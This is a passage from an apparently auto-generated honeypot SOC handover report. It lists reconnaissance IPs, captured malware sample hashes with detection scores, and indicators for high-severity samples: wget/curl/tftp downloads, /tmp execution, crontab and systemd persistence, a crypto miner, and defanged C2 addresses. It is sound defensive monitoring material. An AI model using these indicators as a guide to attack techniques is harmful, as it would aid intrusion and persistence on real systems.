| IR-172ab0cbf011 | HIGH | `193.32.162[.]84` | 2026-12-20 08:05 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
_… 81 more priority case(s) in ir_cases.json_

---

## 📡 Reconnaissance Activity — Grouped by Source IP

> Repeated connect/close sessions with no auth success, commands, or downloads.
> Grouped within a 120-minute window per IP to reduce noise.

| IP | Sessions | First Seen | Last Seen | Duration | Login Attempts | TTPs | Severity |
|---|---|---|---|---|---|---|---|
| `186.195.16[.]41` | **2** | 2026-12-20 00:56 | 2026-12-20 02:18 | 2m | 0 | `T1592` | 🟢 LOW |
| `186.195.16[.]41` | **2** | 2026-12-20 04:41 | 2026-12-20 06:06 | 3m | 0 | `T1592` | 🟢 LOW |
| `186.195.16[.]41` | **2** | 2026-12-20 09:00 | 2026-12-20 10:03 | 3m | 0 | `T1592` | 🟢 LOW |
| `193.32.162[.]84` | **2** | 2026-12-20 07:16 | 2026-12-20 08:11 | 0m | 2 | `T1110.001 · T1592` | 🟢 LOW |
| `195.178.110[.]227` | **2** | 2026-12-20 05:57 | 2026-12-20 06:12 | 0m | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `101.66.165[.]103` | 1 | 2026-12-20 05:43 | 2026-12-20 05:43 | 0s | 0 | `T1592` | 🟢 LOW |
| `102.66.192[.]127` | 1 | 2026-12-20 07:51 | 2026-12-20 07:51 | 13s | 0 | `T1592` | 🟢 LOW |
| `103.49.188[.]186` | 1 | 2026-12-20 03:47 | 2026-12-20 03:49 | 120s | 0 | `T1592` | 🟢 LOW |
| `104.238.118[.]239` | 1 | 2026-12-20 14:20 | 2026-12-20 14:22 | 120s | 0 | `T1592` | 🟢 LOW |
| `104.248.214[.]179` | 1 | 2026-12-20 10:49 | 2026-12-20 10:49 | 0s | 0 | `T1592` | 🟢 LOW |
| `117.250.74[.]67` | 1 | 2026-12-20 12:35 | 2026-12-20 12:35 | 4s | 0 | `T1592` | 🟢 LOW |
| `136.49.191[.]72` | 1 | 2026-12-20 05:18 | 2026-12-20 05:18 | 0s | 0 | `T1592` | 🟢 LOW |
| `14.103.105[.]40` | 1 | 2026-12-20 04:31 | 2026-12-20 04:33 | 120s | 0 | `T1592` | 🟢 LOW |
| `151.243.11[.]160` | 1 | 2026-12-20 11:06 | 2026-12-20 11:07 | 3s | 0 | `T1592` | 🟢 LOW |
| `156.229.21[.]54` | 1 | 2026-12-20 01:58 | 2026-12-20 01:58 | 0s | 0 | `T1592` | 🟢 LOW |
| `164.92.115[.]22` | 1 | 2026-12-20 08:07 | 2026-12-20 08:08 | 45s | 0 | `T1592` | 🟢 LOW |
| `172.202.114[.]239` | 1 | 2026-12-20 11:47 | 2026-12-20 11:47 | 9s | 0 | `T1592` | 🟢 LOW |
| `172.236.228[.]245` | 1 | 2026-12-20 13:08 | 2026-12-20 13:08 | 0s | 0 | `T1592` | 🟢 LOW |
| `176.32.193[.]16` | 1 | 2026-12-20 01:51 | 2026-12-20 01:51 | 0s | 0 | `T1592` | 🟢 LOW |
| `18.116.101[.]220` | 1 | 2026-12-20 08:48 | 2026-12-20 08:48 | 9s | 0 | `T1592` | 🟢 LOW |
| `18.218.118[.]203` | 1 | 2026-12-20 03:18 | 2026-12-20 03:18 | 0s | 0 | `T1592` | 🟢 LOW |
| `181.224.66[.]110` | 1 | 2026-12-20 02:14 | 2026-12-20 02:14 | 0s | 0 | `T1592` | 🟢 LOW |
| `185.100.87[.]24` | 1 | 2026-12-20 10:25 | 2026-12-20 10:25 | 0s | 0 | `T1592` | 🟢 LOW |
| `185.242.226[.]17` | 1 | 2026-12-20 13:04 | 2026-12-20 13:04 | 10s | 0 | `T1592` | 🟢 LOW |
| `185.242.3[.]39` | 1 | 2026-12-20 05:28 | 2026-12-20 05:28 | 0s | 0 | `T1592` | 🟢 LOW |
| `185.247.137[.]248` | 1 | 2026-12-20 05:25 | 2026-12-20 05:25 | 1s | 0 | `T1592` | 🟢 LOW |
| `186.195.16[.]41` | 1 | 2026-12-20 12:10 | 2026-12-20 12:11 | 108s | 0 | `T1592` | 🟢 LOW |
| `186.195.16[.]41` | 1 | 2026-12-20 14:29 | 2026-12-20 14:29 | 9s | 0 | `T1592` | 🟢 LOW |
| `195.170.199[.]248` | 1 | 2026-12-20 10:13 | 2026-12-20 10:13 | 13s | 0 | `T1592` | 🟢 LOW |
| `195.178.110[.]228` | 1 | 2026-12-20 04:28 | 2026-12-20 04:28 | 2s | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `195.178.110[.]232` | 1 | 2026-12-20 05:11 | 2026-12-20 05:11 | 4s | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `195.96.139[.]157` | 1 | 2026-12-20 01:11 | 2026-12-20 01:11 | 2s | 0 | `T1592` | 🟢 LOW |
| `199.165.159[.]81` | 1 | 2026-12-20 04:23 | 2026-12-20 04:23 | 0s | 0 | `T1592` | 🟢 LOW |
| `2.187.150[.]118` | 1 | 2026-12-20 03:27 | 2026-12-20 03:27 | 13s | 0 | `T1592` | 🟢 LOW |
| `2.26.69[.]10` | 1 | 2026-12-20 07:40 | 2026-12-20 07:40 | 0s | 0 | `T1592` | 🟢 LOW |
| `200.138.46[.]90` | 1 | 2026-12-20 07:16 | 2026-12-20 07:16 | 0s | 0 | `T1592` | 🟢 LOW |
| `213.177.179[.]61` | 1 | 2026-12-20 02:58 | 2026-12-20 02:59 | 10s | 0 | `T1592` | 🟢 LOW |
| `213.177.179[.]80` | 1 | 2026-12-20 08:02 | 2026-12-20 08:02 | 10s | 0 | `T1592` | 🟢 LOW |
| `218.72.248[.]106` | 1 | 2026-12-20 11:18 | 2026-12-20 11:18 | 0s | 0 | `T1592` | 🟢 LOW |
| `31.184.195[.]248` | 1 | 2026-12-20 01:14 | 2026-12-20 01:14 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.206.136[.]135` | 1 | 2026-12-20 03:20 | 2026-12-20 03:20 | 4s | 0 | `T1592` | 🟢 LOW |
| `35.206.136[.]135` | 1 | 2026-12-20 06:22 | 2026-12-20 06:22 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.206.183[.]112` | 1 | 2026-12-20 05:59 | 2026-12-20 05:59 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.210.10[.]117` | 1 | 2026-12-20 06:13 | 2026-12-20 06:13 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.210.106[.]159` | 1 | 2026-12-20 06:22 | 2026-12-20 06:22 | 2s | 0 | `T1592` | 🟢 LOW |
| `35.210.123[.]92` | 1 | 2026-12-20 06:35 | 2026-12-20 06:35 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.210.184[.]225` | 1 | 2026-12-20 03:43 | 2026-12-20 03:43 | 0s | 0 | `T1592` | 🟢 LOW |
| `36.134.203[.]156` | 1 | 2026-12-20 01:04 | 2026-12-20 01:06 | 120s | 0 | `T1592` | 🟢 LOW |
| `45.148.10[.]61` | 1 | 2026-12-20 04:25 | 2026-12-20 04:25 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.79.115[.]134` | 1 | 2026-12-20 04:51 | 2026-12-20 04:51 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.79.128[.]205` | 1 | 2026-12-20 11:40 | 2026-12-20 11:40 | 0s | 0 | `T1592` | 🟢 LOW |
| `5.255.174[.]120` | 1 | 2026-12-20 04:23 | 2026-12-20 04:24 | 12s | 0 | `T1592` | 🟢 LOW |
| `64.227.159[.]78` | 1 | 2026-12-20 12:51 | 2026-12-20 12:51 | 5s | 0 | `T1592` | 🟢 LOW |
| `64.62.197[.]107` | 1 | 2026-12-20 07:23 | 2026-12-20 07:23 | 2s | 0 | `T1592` | 🟢 LOW |
| `64.62.197[.]167` | 1 | 2026-12-20 07:23 | 2026-12-20 07:23 | 2s | 0 | `T1592` | 🟢 LOW |
| `65.49.20[.]69` | 1 | 2026-12-20 04:24 | 2026-12-20 04:24 | 0s | 0 | `T1592` | 🟢 LOW |
| `66.132.172[.]138` | 1 | 2026-12-20 11:39 | 2026-12-20 11:39 | 0s | 0 | `T1592` | 🟢 LOW |
| `66.132.186[.]197` | 1 | 2026-12-20 10:31 | 2026-12-20 10:31 | 2s | 0 | `T1592` | 🟢 LOW |
| `66.132.195[.]169` | 1 | 2026-12-20 05:31 | 2026-12-20 05:31 | 0s | 0 | `T1592` | 🟢 LOW |
| `66.205.236[.]194` | 1 | 2026-12-20 13:39 | 2026-12-20 13:39 | 12s | 0 | `T1592` | 🟢 LOW |
| `66.228.62[.]150` | 1 | 2026-12-20 12:39 | 2026-12-20 12:39 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]120` | 1 | 2026-12-20 02:56 | 2026-12-20 02:56 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]120` | 1 | 2026-12-20 05:00 | 2026-12-20 05:00 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]158` | 1 | 2026-12-20 11:49 | 2026-12-20 11:49 | 8s | 0 | `T1592` | 🟢 LOW |
| `77.90.185[.]14` | 1 | 2026-12-20 05:36 | 2026-12-20 05:36 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.90.185[.]14` | 1 | 2026-12-20 10:14 | 2026-12-20 10:14 | 0s | 0 | `T1592` | 🟢 LOW |
| `82.2.222[.]240` | 1 | 2026-12-20 12:14 | 2026-12-20 12:15 | 13s | 0 | `T1592` | 🟢 LOW |
| `85.138.110[.]229` | 1 | 2026-12-20 11:08 | 2026-12-20 11:08 | 0s | 0 | `T1592` | 🟢 LOW |
| `85.155.15[.]188` | 1 | 2026-12-20 02:02 | 2026-12-20 02:02 | 10s | 0 | `T1592` | 🟢 LOW |
| `85.155.15[.]188` | 1 | 2026-12-20 08:33 | 2026-12-20 08:34 | 10s | 0 | `T1592` | 🟢 LOW |
| `85.155.15[.]188` | 1 | 2026-12-20 12:58 | 2026-12-20 12:58 | 10s | 0 | `T1592` | 🟢 LOW |
| `85.217.149[.]5` | 1 | 2026-12-20 08:52 | 2026-12-20 08:52 | 0s | 0 | `T1592` | 🟢 LOW |
| `85.217.149[.]55` | 1 | 2026-12-20 11:55 | 2026-12-20 11:55 | 0s | 0 | `T1592` | 🟢 LOW |
| `86.54.31[.]34` | 1 | 2026-12-20 09:16 | 2026-12-20 09:16 | 0s | 0 | `T1592` | 🟢 LOW |
| `87.250.212[.]48` | 1 | 2026-12-20 09:07 | 2026-12-20 09:09 | 120s | 0 | `T1592` | 🟢 LOW |
| `88.129.165[.]39` | 1 | 2026-12-20 11:20 | 2026-12-20 11:21 | 33s | 0 | `T1592` | 🟢 LOW |
| `88.185.192[.]51` | 1 | 2026-12-20 12:03 | 2026-12-20 12:03 | 0s | 0 | `T1592` | 🟢 LOW |
| `89.248.172[.]12` | 1 | 2026-12-20 03:23 | 2026-12-20 03:24 | 31s | 0 | `T1592` | 🟢 LOW |
| `90.24.58[.]236` | 1 | 2026-12-20 04:06 | 2026-12-20 04:06 | 0s | 0 | `T1592` | 🟢 LOW |
| `92.118.39[.]49` | 1 | 2026-12-20 10:22 | 2026-12-20 10:22 | 10s | 0 | `T1592` | 🟢 LOW |
| `92.118.39[.]75` | 1 | 2026-12-20 03:46 | 2026-12-20 03:46 | 10s | 0 | `T1592` | 🟢 LOW |
| `95.238.57[.]144` | 1 | 2026-12-20 08:27 | 2026-12-20 08:27 | 0s | 0 | `T1592` | 🟢 LOW |

---

## 🦠 Malware Analysis Results (49 sample(s))

| File | Type | SHA-256 (short) | Threat Score | Severity | VT Detections |
|---|---|---|---|---|---|
| `0056cc09cf81211b753d79839e3399935a2aa6dd0217232a294f3953b9a7fc26` | ELF Binary (Linux executable) (AArch64 64-bit) | `0056cc09cf81211b...` | 30/100 | 🟢 LOW | **2/75** 🔴 |
| `00b374d5249b32ab298f86c2137962e6bf1f71e03c4db8e3ae169b601480d730` | Python Script | `00b374d5249b32ab...` | 66/100 | 🟡 MEDIUM | **16/73** 🔴 |
| `00deea7003eef2f30f2c84d1497a42c1f375d802ddd17bde455d5fde2a63631f` | ELF Binary (Linux executable) (x86-64 64-bit) | `00deea7003eef2f3...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `0136e2f3dda2e48ca15b2bab1027095ca15fb573294e3904a53e6913dfc62ab6` | ELF Binary (Linux executable) (MIPS 32-bit) | `0136e2f3dda2e48c...` | 64/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `01ba4719c80b6fe911b091a7c05124b64eeece964e09c058ef8f9805daca546b` | Unknown binary | `01ba4719c80b6fe9...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `026cc4f630776e0c9d42905bf3e9b048fda4da68d58c66e4a2e5bb3d8a9d787c` | ELF Binary (Linux executable) (x86-64 64-bit) | `026cc4f630776e0c...` | 31/100 | 🟢 LOW | **4/75** 🔴 |
| `048e374baac36d8cf68dd32e48313ef8eb517d647548b1bf5f26d2d0e2e3cdc7` | ELF Binary (Linux executable) (x86 32-bit) | `048e374baac36d8c...` | 44/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `049a2ed3406e7c70ce358c108d1f57001d6f2f1f924215f06d9e43b6c213f62b` | ELF Binary (Linux executable) (ARM 32-bit) | `049a2ed3406e7c70...` | 42/100 | 🟡 MEDIUM | **30/75** 🔴 |
| `04fcb4584d4de9deb015261bed95adfe0ac7e399503cff848908c1675e196148` | Bash Script | `04fcb4584d4de9de...` | 57/100 | 🟡 MEDIUM | **18/75** 🔴 |
| `0583d9e18684b6297a1219d34dd99c1045658f58c3e9a74ca060d8499a5a0439` | Shell Script | `0583d9e18684b629...` | 70/100 | 🔴 HIGH | **2/75** 🔴 |
| `05af569c3595b01e0724bc96c989105467952fd22a8681a716cfa22ec070d78c` | ELF Binary (Linux executable) (unknown (e_machine=0x04) 32-bit) | `05af569c3595b01e...` | 84/100 | 🔴 HIGH | **37/75** 🔴 |
| `062ba629c7b2b914b289c8da0573c179fe86f2cb1f70a31f9a1400d563c3042a` | ELF Binary (Linux executable) (x86-64 64-bit) | `062ba629c7b2b914...` | 43/100 | 🟡 MEDIUM | **33/75** 🔴 |
| `06901d0a279cc5a062c5de6903102edbcface166424935b01d984580c3d7a928` | Bash Script | `06901d0a279cc5a0...` | 50/100 | 🟡 MEDIUM | Not in VT |
| `072cdf382cce83bc1a59d196a09b6dd1beca38a7a697f30f826633c836952442` | Bash Script | `072cdf382cce83bc...` | 57/100 | 🟡 MEDIUM | **19/75** 🔴 |
| `07c0a0af63dde8dc2e36dc58b630dcad6563263e992877aaa704530afb8a5656` | ELF Binary (Linux executable) (ARM 32-bit) | `07c0a0af63dde8dc...` | 86/100 | 🔴 HIGH | **40/75** 🔴 |
| `0886e17b38d09ef7b0855a2394dd33454939edb3f33a43096c93e0dccfe6a81c` | ELF Binary (Linux executable) (x86-64 64-bit) | `0886e17b38d09ef7...` | 34/100 | 🟢 LOW | **10/75** 🔴 |
| `094d2147548839ba5ed36d884983aaf14bd7ae650095dec96a1cf537d3b23b48` | ELF Binary (Linux executable) (x86-64 64-bit) | `094d2147548839ba...` | 45/100 | 🟡 MEDIUM | **39/74** 🔴 |
| `09591253a95411d60c2b0d5384924aa7cafbceec1467c951c6bbb1655d748f0b` | ELF Binary (Linux executable) (unknown (e_machine=0x5d) 32-bit) | `09591253a95411d6...` | 86/100 | 🔴 HIGH | **41/75** 🔴 |
| `0964db06ea15cd9f97028f20c8dc86c1f8a409c8e9d5101ef93f054f7e4cd5e9` | ELF Binary (Linux executable) (ARM 32-bit) | `0964db06ea15cd9f...` | 30/100 | 🟢 LOW | Not in VT |
| `0b5fec6e8ed11eb6d3e389cc82184d2f15121e35e4c56f1570af01230cb2d84b` | Unknown binary | `0b5fec6e8ed11eb6...` | 0/100 | 🟢 LOW | Not in VT |
| `0c082e5b76630d08145c7badd020060e0ce50e333a9f28d39fe15ad6afc49d77` | Bash Script | `0c082e5b76630d08...` | 57/100 | 🟡 MEDIUM | **18/75** 🔴 |
| `0c99433c7d433d65ab890dcee20b330f262379d532bc76f91e18f09ecfa5fb54` | Shell Script | `0c99433c7d433d65...` | 30/100 | 🟢 LOW | 0/75 ✅ |
| `0cd01e621dce7d42e6d6db50ef3e16170e3b737586863ec600826c7b0d3ed423` | Unknown binary | `0cd01e621dce7d42...` | 0/100 | 🟢 LOW | Not in VT |
| `0db4656687a425c47d19000db866db52c7e415dbfaf6b5c651adcb9275ab23ca` | Unknown binary | `0db4656687a425c4...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `0dc95fb4077cce0bff19aa1a77109d059dff6503bbf6c1b0dd2f41fc0a4c88e7` | Unknown binary | `0dc95fb4077cce0b...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `0de787cffbec4dcc42e0ecd9491795c7dfe8fe4a955cb67a87544d5c36070982` | ELF Binary (Linux executable) (x86-64 64-bit) | `0de787cffbec4dcc...` | 43/100 | 🟡 MEDIUM | **34/75** 🔴 |
| `0fad00ddec16b67f3131aa4efffbe32d78fca178407895920b7549667d7bbfbf` | Bash Script | `0fad00ddec16b67f...` | 70/100 | 🔴 HIGH | **25/75** 🔴 |
| `107a9bfb3d0bb71a33ae17a9eac844a7a7562270a09b5ccce608a78316df0222` | ELF Binary (Linux executable) (x86 32-bit) | `107a9bfb3d0bb71a...` | 35/100 | 🟢 LOW | **13/75** 🔴 |
| `11707e3902992c8e20e19de09cbc78381e43234c4560a706a031fe01ce7e96fb` | ELF Binary (Linux executable) (x86-64 64-bit) | `11707e3902992c8e...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `12de77bef9500e41c76a2200bc6fa712e7e3fc188dfdd92a764a22c3421b7208` | ELF Binary (Linux executable) (x86-64 64-bit) | `12de77bef9500e41...` | 44/100 | 🟡 MEDIUM | **35/75** 🔴 |
| `13960b7e69159907f67f84ce6398d29f73686602ef2c36d837237288f4fe8785` | Bash Script | `13960b7e69159907...` | 58/100 | 🟡 MEDIUM | **20/75** 🔴 |
| `155f0ec763ff3db0f48796e55d1401620dd739d66ab88a8dd78d8fae18cfc79f` | Shell Script | `155f0ec763ff3db0...` | 56/100 | 🟡 MEDIUM | **15/75** 🔴 |
| `16254f69dc7011bdd51beb489af5e9825959e4098e565332da99f8cb58b7a76e` | ELF Binary (Linux executable) (x86 32-bit) | `16254f69dc7011bd...` | 30/100 | 🟢 LOW | **1/75** 🔴 |
| `163cb287fd8f81c13901eb4ddaea2db326213f4d2095e0e64321b9afd8300480` | ELF Binary (Linux executable) (x86 32-bit) | `163cb287fd8f81c1...` | 36/100 | 🟢 LOW | **15/75** 🔴 |
| `16d3440fcc067823afc44dcbccea9fbbc2f8c68ae53b7aea45f9adff4c127086` | Bash Script | `16d3440fcc067823...` | 65/100 | 🟡 MEDIUM | **14/72** 🔴 |
| `183fb8e38eeb1160f392f6d3c473752bc5b183a5c744f23a31dcc5ae2fda87f5` | Bash Script | `183fb8e38eeb1160...` | 83/100 | 🔴 HIGH | **31/70** 🔴 |
| `1858c51b58e913ca8d868ea94493ad1c74fad15ce283d94c10c22ceb3e92541d` | ELF Binary (Linux executable) (AArch64 64-bit) | `1858c51b58e913ca...` | 42/100 | 🟡 MEDIUM | **32/75** 🔴 |
| `187b67e5e2116293144f4009b1f224ed09eea924dd4ade00741a66792a63b45a` | ELF Binary (Linux executable) (x86-64 64-bit) | `187b67e5e2116293...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `1913ed2ad175632b1b75e99bf5e291f551302b16dea51df318379e77a36f1ce9` | ELF Binary (Linux executable) (MIPS 32-bit) | `1913ed2ad175632b...` | 86/100 | 🔴 HIGH | **42/75** 🔴 |
| `1946ee7ec655de32199ce87390699db1e18d80438bdf01f3b813a929e5cce4e6` | ELF Binary (Linux executable) (MIPS 32-bit) | `1946ee7ec655de32...` | 58/100 | 🟡 MEDIUM | **45/75** 🔴 |
| `197c74408e15bd1168105f564f96aace4fd4819961b724630bf5a6be4878daf8` | Bash Script | `197c74408e15bd11...` | 70/100 | 🔴 HIGH | **27/75** 🔴 |
| `19e78c00d07f011fcb708ffb12f8dd2fd0f1e57faaf21129b53c7f68ae611e60` | ELF Binary (Linux executable) (x86-64 64-bit) | `19e78c00d07f011f...` | 45/100 | 🟡 MEDIUM | **39/75** 🔴 |
| `1b3d42e9c13d4d3c0ac6b6aa1584d060b3bc354936be815e12c9a243a470c7f3` | Shell Script | `1b3d42e9c13d4d3c...` | 52/100 | 🟡 MEDIUM | **5/74** 🔴 |
| `1bc1c784057dc4e36fcc913fe03b1f0cae8474063b486ae3443b9ef8bced9548` | Bash Script | `1bc1c784057dc4e3...` | 50/100 | 🟡 MEDIUM | Not in VT |
| `1bd3745a4f9043ead807d7777669b0dbf5b56985e5b3dd9d7cff8384154ea4a8` | ELF Binary (Linux executable) (x86-64 64-bit) | `1bd3745a4f9043ea...` | 45/100 | 🟡 MEDIUM | **40/76** 🔴 |
| `1c847d3bd3ef4bf7e21a7091f1479e0e2ca432585ebea996653845b9adfb150e` | ELF Binary (Linux executable) (x86-64 64-bit) | `1c847d3bd3ef4bf7...` | 46/100 | 🟡 MEDIUM | **40/75** 🔴 |
| `1d64be0ba1bd9924c3e29ae460db9407e4e33afeb864c9e39377ae4a87fa09db` | Shell Script | `1d64be0ba1bd9924...` | 72/100 | 🔴 HIGH | **7/75** 🔴 |
| `1e5e56d2ffc990b1dd966e12a02d89d7dcad92c2f23c34834fbfa8c792d56520` | Unknown binary | `1e5e56d2ffc990b1...` | 22/100 | 🟢 LOW | **30/75** 🔴 |
| `1e70b63472772e3f5092ffe9c3573470e73590e6ab6d93fdcede1d368a5fd72d` | Bash Script | `1e70b63472772e3f...` | 60/100 | 🟡 MEDIUM | **27/75** 🔴 |

**Suspicious Indicators — HIGH Severity Samples:**

_`0583d9e18684b6297a1219d34dd99c1045658f58c3e9a74ca060d8499a5a0439` (0583d9e18684b6297a1219d3...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `Hardware recon` — `cat /proc/cpuinfo`

_`05af569c3595b01e0724bc96c989105467952fd22a8681a716cfa22ec070d78c` (05af569c3595b01e0724bc96...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Execution from /tmp` — `/tmp/.kworker`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `RC script persistence` — `/etc/rc.`
- `Systemd persistence` — `systemctl enable`
- `IP:Port (possible C2)` — `64.89.161[.]96:55487`

_`07c0a0af63dde8dc2e36dc58b630dcad6563263e992877aaa704530afb8a5656` (07c0a0af63dde8dc2e36dc58...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Execution from /tmp` — `/tmp/bot`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `RC script persistence` — `/etc/rc.`
- `Systemd persistence` — `systemctl enable`
- `IP:Port (possible C2)` — `64.89.160[.]222:55487`

_`09591253a95411d60c2b0d5384924aa7cafbceec1467c951c6bbb1655d748f0b` (09591253a95411d60c2b0d53...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `Download via ftpget` — `ftpget`
- `Execution from /tmp` — `/tmp/condi`
- `IP:Port (possible C2)` — `255.255.255[.]255:1900`

_`0fad00ddec16b67f3131aa4efffbe32d78fca178407895920b7549667d7bbfbf` (0fad00ddec16b67f3131aa4e...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `chmod +x (make executable)` — `chmod +x`

_`183fb8e38eeb1160f392f6d3c473752bc5b183a5c744f23a31dcc5ae2fda87f5` (183fb8e38eeb1160f392f6d3...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `Download via ftpget` — `ftpget`
- `chmod +x (make executable)` — `chmod +x`

_`1913ed2ad175632b1b75e99bf5e291f551302b16dea51df318379e77a36f1ce9` (1913ed2ad175632b1b75e99b...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `IP:Port (possible C2)` — `255.255.255[.]255:1900`
- `Crypto miner binary` — `xmrig`

_`197c74408e15bd1168105f564f96aace4fd4819961b724630bf5a6be4878daf8` (197c74408e15bd1168105f56...)_
- `Execution from /tmp` — `/tmp/clean_file`
- `Base64 decode (obfuscation)` — `base64 -d`
- `Cron persistence` — `crontab`

_`1d64be0ba1bd9924c3e29ae460db9407e4e33afeb864c9e39377ae4a87fa09db` (1d64be0ba1bd9924c3e29ae4...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Hardware recon` — `cat /proc/cpuinfo`
- `IP:Port (possible C2)` — `198.144.179[.]82:80`

---

## 🌐 Top Attacker IPs by Abuse Score

| IP | Country | ISP | Abuse Score | OTX Pulses |
|---|---|---|---|---|
| `64.62.197[.]167` | US | The Shadowserver Foundation, Inc. | **100** ⚠️ | 0 |
| `186.195.16[.]41` | BR | BRASIL TECPAR | AMIGO | AVATO | **100** ⚠️ | 19 |
| `80.94.95[.]118` | RO | UNMANAGED LTD | **100** ⚠️ | 50 |
| `92.118.39[.]49` | RO | DMZHOST | **100** ⚠️ | 50 |
| `66.132.195[.]169` | US | Censys, Inc. | **100** ⚠️ | 45 |
| `95.238.57[.]144` | IT | Telecom Italia S.p.A. | **100** ⚠️ | 2 |
| `66.205.236[.]194` | CA | UPTele Inc. | **100** ⚠️ | 25 |
| `69.181.53[.]193` | US | Comcast Cable Communications Holdings, Inc | **100** ⚠️ | 35 |
| `45.61.187[.]220` | US | FranTech Solutions | **100** ⚠️ | 50 |
| `103.95.40[.]58` | ID | PT. PARSAORAN GLOBAL DATATRANS (JTT) | **100** ⚠️ | 50 |

---

## 🎯 Top TTPs Observed (MITRE ATT&CK)

| TTP ID | Count |
|---|---|
| [T1592](https://attack.mitre.org/techniques/T1592) | 223 |
| [T1078](https://attack.mitre.org/techniques/T1078) | 209 |
| [T1059.004](https://attack.mitre.org/techniques/T1059/004) | 139 |
| [T1110.001](https://attack.mitre.org/techniques/T1110/001) | 5 |
| [T1083](https://attack.mitre.org/techniques/T1083) | 3 |

---

## 🔕 False Positive Summary (37 filtered)

| Reason | Count |
|---|---|
| AbuseIPDB score 0 below threshold 25 | 18 |
| AbuseIPDB score 16 below threshold 25 | 1 |
| AbuseIPDB score 17 below threshold 25 | 1 |
| Mass-scanner pattern: no commands, no downloads, ≤2 login attempts | 17 |

> FP threshold: AbuseIPDB score < 25. Known scanner ISPs auto-filtered.

---

## ⚙️ Pipeline Health

| Tool | Role | Status |
|---|---|---|
| Tool 05  | Network Monitor (port 2222) | ✅ HEALTHY |
| Tool 26  | Incident Timeline Generator | ✅ 330 cases |
| Tool 34  | Credential Extractor        | ✅ 784 attempts |
| Tool 35  | SSH Fingerprint Aggregator  | ✅ 23 fingerprints |
| Tool 36  | Command Clustering          | ✅ 156 clusters |
| Tool 27  | Threat Intel Feeder         | ✅ 144 IPs enriched |
| Tool 29  | False Positive Tracker      | ✅ 37 filtered (11.2%) |
| Tool 30  | Metric Exporter             | ✅ stats.json written |
| Tool 30b | ASN Clustering              | ✅ 82 ASNs |
| Tool 31  | Malware Analyzer            | ✅ 49 files |
| Tool 33  | YARA Classifier             | ✅ 39 classified |
| Tool 28  | SOC Handover Report         | ✅ This report (v2.2) |

> **Report grouping:** 206 priority case(s) shown individually · 82 recon entry/entries in table (5 group(s) consolidating 10 session(s)).

---

## 📋 Standing Orders for Next Shift

- [ ] Verify honeypot is HEALTHY (Tool 05 green)
- [ ] Review any new HIGH/CRITICAL priority cases above
- [ ] Check AbuseIPDB for newly reported IPs from this shift
- [ ] If Cowrie captures a download, verify Tool 31 ran and check malware section
- [ ] Integrity baseline auto-recreates every 2 hours via pipeline

---

## 🛡️ CIS Controls Snapshot

| Control | Name | Status | Evidence |
|---|---|---|---|
| CIS-1 | Asset Inventory | ACTIVE | assets.json updated every pipeline run by Tool 05 — covers VM2 directly and VM1 via SSH relay |
| CIS-2 | Software Inventory | MONITORING | data/tool_manifest.json (pipeline.yml tools) + data/tool_manifest_enriched.json (enriched_corpus.yml tools) — both auto-generated each run, together tracking all active tools across both workflows, languages, and I/O paths |
| CIS-3 | Data Protection | ACTIVE | R2 archive encrypted at rest — thirha-raw-archive |
| CIS-4 | Secure Configuration | ACTIVE | haproxy.cfg, cowrie.cfg, VCN rules in config/ |
| CIS-5 | Account Management | ACTIVE | Two key pairs, dedicated cowrie user, no shared credentials |
| CIS-6 | Access Control | ACTIVE | Pipeline key vs personal key separation, GitHub Secrets |
| CIS-7 | Vulnerability Management | MONITORING | Oracle security patches — pending regular cadence |
| CIS-8 | Audit Log Management | ACTIVE | cowrie.json + cowrie.log dual streams, 59-day corpus |
| CIS-9 | Email/Web Protection | PLANNED | cloudflared tunnels planned — direct IP exposure currently |
| CIS-10 | Malware Defence | ACTIVE | Tool 31 malware analysis + Tool 33 YARA classification |
| CIS-11 | Data Recovery | ACTIVE | R2 archive, EBS snapshots, runbook recovery procedures |
| CIS-12 | Network Infrastructure | ACTIVE | VCN private networking, HAProxy TCP LB, Cloudflare DNS |

---

_Generated by THIR · Tool 28 v2.3 · SOC Handover Report Generator_  
_Pipeline: `Aegispub/thir-ha · Oracle Cloud HA_  
_Report time: 2026-12-20T16:32:47Z_
